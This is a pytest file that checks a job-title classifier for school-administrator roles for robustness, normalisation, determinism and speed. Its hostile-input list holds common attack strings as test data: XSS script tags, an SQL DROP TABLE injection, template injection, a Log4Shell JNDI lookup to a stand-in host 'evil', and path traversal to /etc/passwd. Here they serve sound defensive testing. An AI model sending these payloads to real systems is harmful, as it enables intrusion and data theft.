"""jobsweep/filters.py under hostile input.

``classify_role`` runs over every title from every scraper, every day. A
single raise kills the district (or the whole run). Scraped titles arrive with
HTML entities, non-breaking spaces, emoji, zero-width characters and
occasionally 4 KB of concatenated page text. The contract is absolute: pure,
deterministic, no network, **never raises**.
"""

from __future__ import annotations

import time

import pytest

from jobsweep.filters import classify_role

VALID_BUCKETS = {
    "school_admin",
    "district_admin",
    "curriculum_instruction",
    "executive",
    "excluded",
}


def _assert_valid(result, label: str):
    assert isinstance(result, dict), f"{label}: returned {type(result)}"
    assert isinstance(result.get("keep"), bool), f"{label}: keep is {result.get('keep')!r}"
    assert result.get("bucket") in VALID_BUCKETS, f"{label}: bucket is {result.get('bucket')!r}"
    assert isinstance(result.get("reason"), str), f"{label}: reason is {result.get('reason')!r}"


# ---------------------------------------------------------------------------
# Never raises
# ---------------------------------------------------------------------------

class _ExplodingStr:
    """An object whose string conversion fails -- the nastiest input shape."""

    def __str__(self):  # pragma: no cover - the point is that it raises
        raise RuntimeError("__str__ exploded")

    __repr__ = __str__


HOSTILE_TITLES = [
    None,
    "",
    " ",
    "\t\n\r ",
    "\x00",
    "\x00Principal\x00",
    "​​Principal",          # zero-width spaces
    "﻿Principal",                # BOM
    "Assistant Principal",       # non-breaking space
    "Principal" * 200,
    "A" * 500,
    "A" * 10000,
    "Assistant " * 2000 + "Principal",
    "<script>alert(1)</script>",
    "<script>alert(1)</script>Principal",
    "Principal <img src=x onerror=alert(1)>",
    "Director of Curriculum &amp; Instruction",
    "Assistant&nbsp;Principal",
    "Dean&#39;s Designee",
    "&lt;Principal&gt;",
    "Principal 🎓",
    "🎓🎓🎓",
    "Principal — Añejo Elementary",
    "Príncipal",                      # accented near-miss
    "校長",                            # non-latin
    "Принципал",
    "Principaĺ",                # combining accent
    "'; DROP TABLE jobs; --",
    "{{7*7}}",
    "${jndi:ldap://evil/x}",
    "../../etc/passwd",
    "%s%s%s%n",
    "Principal\nAssistant Principal\nTeacher",
    "|".join(["Teacher"] * 500),
]


@pytest.mark.parametrize("title", HOSTILE_TITLES, ids=lambda t: repr(t)[:40])
def test_hostile_titles_never_raise(title):
    _assert_valid(classify_role(title), repr(title)[:60])


NON_STRING_TITLES = [0, 1, 3.14, True, [], {}, (), set(), b"Principal", object(), _ExplodingStr()]


@pytest.mark.parametrize("title", NON_STRING_TITLES, ids=lambda t: type(t).__name__)
def test_non_string_titles_never_raise(title):
    """The contract says ``title: str``, but a scraper that yields a dict or a
    None field must not take the run down. No opinion on the verdict here --
    only that it returns a valid result instead of raising."""
    _assert_valid(classify_role(title), type(title).__name__)


@pytest.mark.parametrize("title", [None, "", "   ", "\t\n"])
def test_empty_titles_are_not_kept(title):
    """An untitled posting cannot be judged in scope, so it must not be."""
    assert classify_role(title)["keep"] is False


# ---------------------------------------------------------------------------
# Normalization: the same role written five different ways
# ---------------------------------------------------------------------------

CANONICAL = "Assistant Principal"

EQUIVALENT_FORMS = [
    "Assistant Principal",
    "assistant principal",
    "ASSISTANT PRINCIPAL",
    "AsSiStAnT pRiNcIpAl",
    "  Assistant Principal  ",
    "\tAssistant Principal\n",
    "Assistant  Principal",
    "Assistant Principal",
    "Assistant\tPrincipal",
    "Asst. Principal",
    "Asst Principal",
    "ASST. PRINCIPAL",
    "Assistant Principal (0.5 FTE)",
    "Assistant Principal - 1.0 FTE",
    "Assistant Principal, 2026-27",
    "Assistant&nbsp;Principal",
    "Assistant Principal​",
]


@pytest.mark.parametrize("variant", EQUIVALENT_FORMS, ids=lambda v: repr(v)[:40])
def test_formatting_variants_classify_the_same_as_canonical(variant):
    expected = classify_role(CANONICAL)
    actual = classify_role(variant)
    assert actual["keep"] == expected["keep"], f"{variant!r} -> keep={actual['keep']}, expected {expected['keep']}"
    assert actual["bucket"] == expected["bucket"], (
        f"{variant!r} -> bucket={actual['bucket']!r}, expected {expected['bucket']!r}"
    )


@pytest.mark.parametrize(
    "title",
    [
        "Director of Curriculum &amp; Instruction",
        "Director of Curriculum &#38; Instruction",
        "Curriculum &amp; Instruction Coordinator",
    ],
)
def test_html_entities_do_not_hide_an_in_scope_role(title):
    """AppliTrack and Oracle HCM both emit entity-encoded titles. If the
    filter matches on the raw string, '&amp;' splits 'Curriculum &
    Instruction' and the posting is dropped silently."""
    assert classify_role(title)["keep"] is True, f"entity-encoded title dropped: {title!r}"


def test_in_scope_keyword_late_in_a_long_title_is_still_found():
    """500-char titles happen when a scraper grabs a whole table cell."""
    # "Join our team. " is 15 chars, so 30 copies is only 450 — the slice to
    # 480 was a no-op and the fixture never reached the 500-char shape it
    # claims to test. 40 copies (600 chars) makes the slice real.
    padded = ("Join our team. " * 40)[:480] + " Assistant Principal"
    assert len(padded) >= 490
    assert classify_role(padded)["keep"] is True


# ---------------------------------------------------------------------------
# Purity, determinism, speed
# ---------------------------------------------------------------------------

def test_repeated_calls_are_identical():
    titles = [
        "Principal",
        "Wrestling Coach",
        "Director of Curriculum and Instruction",
        "Custodian",
        "",
        None,
        "Assistant Principal (0.5 FTE)",
    ]
    first = [classify_role(t) for t in titles]
    second = [classify_role(t) for t in titles]
    third = [classify_role(t) for t in reversed(titles)][::-1]
    assert first == second == third, "classify_role is not deterministic"


def test_interleaving_calls_does_not_leak_state():
    """A module-level 'last match' cache would make the verdict depend on
    call order. Interleave a keep and a drop many times."""
    for _ in range(50):
        assert classify_role("Principal")["keep"] is True
        assert classify_role("Custodian")["keep"] is False
        assert classify_role("Wrestling Coach")["keep"] is False
        assert classify_role("Assistant Superintendent")["keep"] is True


def test_classify_role_is_fast_enough_for_thousands_of_titles():
    """5k titles is a plausible day across 60 districts. Anything slow here
    means a pathological regex -- or an LLM call that should not be in the
    pure path (the network guard would already have failed the test)."""
    titles = ["Assistant Principal - Building %d" % i for i in range(5000)]
    started = time.monotonic()
    for title in titles:
        classify_role(title)
    elapsed = time.monotonic() - started
    assert elapsed < 5.0, f"classify_role took {elapsed:.2f}s for 5000 titles"


def test_pathological_title_does_not_hang():
    """Catastrophic regex backtracking shows up with repeated near-matches."""
    nasty = ("Assistant " * 5000) + "X"
    started = time.monotonic()
    classify_role(nasty)
    elapsed = time.monotonic() - started
    assert elapsed < 2.0, f"pathological title took {elapsed:.2f}s -- likely regex backtracking"
